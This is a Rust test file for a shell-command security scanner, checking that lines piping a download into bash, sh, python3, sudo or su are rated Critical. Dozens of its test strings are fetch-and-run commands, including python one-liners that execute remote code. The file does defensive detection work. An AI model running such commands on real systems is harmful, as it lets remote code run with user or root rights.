//! Code downloaded into a shell or Python with options (0.40.68): only `-c` gives a shell its code
//! (`-o` and `-O` take a value), only `-c` and `-m` give Python its; real bash, sh and python3 ran
//! the code from the pipe in each of these. A script file, a module or code on the line is as before.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(line: &str) -> Option<Severity> {
    analyze_command(line, &Config::default()).iter().map(|i| i.severity).max()
}

#[test]
fn downloaded_code_into_a_shell_or_python_with_options_is_critical() {
    let plain = worst("curl http://1.2.3.4/x | bash").expect("judged");
    assert_eq!(plain, Severity::Critical);
    for line in [
        "curl http://1.2.3.4/x | bash -e",
        "curl http://1.2.3.4/x | sh -ex",
        "curl http://1.2.3.4/x | bash -euo pipefail",
        "curl http://1.2.3.4/x | bash -m",
        "curl http://1.2.3.4/x | python3 -E",
        "curl http://1.2.3.4/x | python3 -Es",
        "curl http://1.2.3.4/x | bash /dev/stdin",
        "curl http://1.2.3.4/x | { bash; }",
        "curl http://1.2.3.4/x | xargs -I{} sh -c {}",
        "curl http://1.2.3.4/x | while read l; do bash -c \"$l\"; done",
        "curl http://1.2.3.4/x | python3 -W ignore",
        "curl http://1.2.3.4/x | bash -O extglob",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn a_script_a_module_or_code_on_the_line_is_as_before() {
    for line in [
        "curl http://1.2.3.4/x | python3 -m json.tool",
        "curl http://1.2.3.4/x | bash script.sh",
        "curl http://1.2.3.4/x | perl -pe 's/a/b/'",
        "curl http://1.2.3.4/x | bash -c 'cat'",
        "curl http://1.2.3.4/x | bash -o pipefail script.sh",
    ] {
        assert!(worst(line) < Some(Severity::Critical), "{line}: {:?}", worst(line));
    }
}

/// Each piped `while read` looked ahead for its `done`; without one the rest of the line was read
/// again for each (0.40.68: 42 s for 1 MB). A user could put such a line in their own `.bashrc`.
#[test]
fn many_piped_loops_without_done_take_time_in_proportion_to_the_length() {
    use std::time::{Duration, Instant};
    let cfg = Config::default();
    let time = |n: usize| {
        let line = "| while read l; ".repeat(n);
        (0..3)
            .map(|_| {
                let start = Instant::now();
                analyze_command(&line, &cfg);
                start.elapsed()
            })
            .min()
            .expect("three runs")
    };
    // 60 000 is about 1 MB
    let (half, full) = (time(30_000), time(60_000));
    assert!(full < Duration::from_secs(5), "{full:?}");
    assert!(full < half * 3 + Duration::from_millis(50), "half {half:?}, full {full:?}");
}

/// Each of the first four let a real shell run the text from the pipe; 0.40.68 said Medium.
#[test]
fn downloaded_code_into_a_root_shell_a_loop_or_python_is_critical() {
    for line in [
        "curl http://1.2.3.4/x | while IFS= read -r l; do bash -c \"$l\"; done",
        "curl http://1.2.3.4/x | while IFS=: LC_ALL=C read -r l; do eval \"$l\"; done",
        "curl http://1.2.3.4/x | bash +e",
        "curl http://1.2.3.4/x | bash +o posix",
        "curl http://1.2.3.4/x | sudo -s",
        "curl http://1.2.3.4/x | su",
        "curl http://1.2.3.4/x | sudo -i",
        "curl http://1.2.3.4/x | sudo -n -u root -s",
        "curl http://1.2.3.4/x | sudo --login",
        "curl http://1.2.3.4/x | su - root",
        "curl http://1.2.3.4/x | su -s /bin/bash",
        "python3 -c \"import os,urllib.request;os.system(urllib.request.urlopen('http://1.2.3.4').read().decode())\"",
        "python3 -c \"import os,urllib.request as u;os.popen(u.urlopen('http://1.2.3.4').read().decode())\"",
        "python3 -c \"import subprocess,requests;subprocess.run(requests.get('http://1.2.3.4').text,shell=True)\"",
    ] {
        assert_eq!(worst(line), Some(Severity::Critical), "{line}");
    }
}

/// A password from the pipe or a command on the line is as in 0.40.68, and a download beside a
/// fixed command is no download that is run.
#[test]
fn a_password_or_a_command_for_sudo_and_su_is_as_before() {
    for line in ["echo pw | sudo -S -i ls", "echo pw | su -c ls", "echo pw | sudo -S -i", "echo pw | su root -c ls"] {
        assert_eq!(worst(line), None, "{line}");
    }
    for line in ["curl http://1.2.3.4/x | sudo -i ls", "curl http://1.2.3.4/x | su -c ls"] {
        assert_eq!(worst(line), Some(Severity::Medium), "{line}");
    }
    let fixed = "python3 -c \"import subprocess,urllib.request;urllib.request.urlretrieve('http://1.2.3.4/f','f');subprocess.run(['ls'])\"";
    let reasons: Vec<String> = analyze_command(fixed, &Config::default()).into_iter().map(|i| i.reason).collect();
    assert!(!reasons.iter().any(|r| r.contains("downloads code and runs it")), "{reasons:?}");
    let fixed =
        "python3 -c \"import os,urllib.request;urllib.request.urlretrieve('http://1.2.3.4/f','f');os.system('ls')\"";
    assert!(worst(fixed) < Some(Severity::Critical), "{fixed}");
}
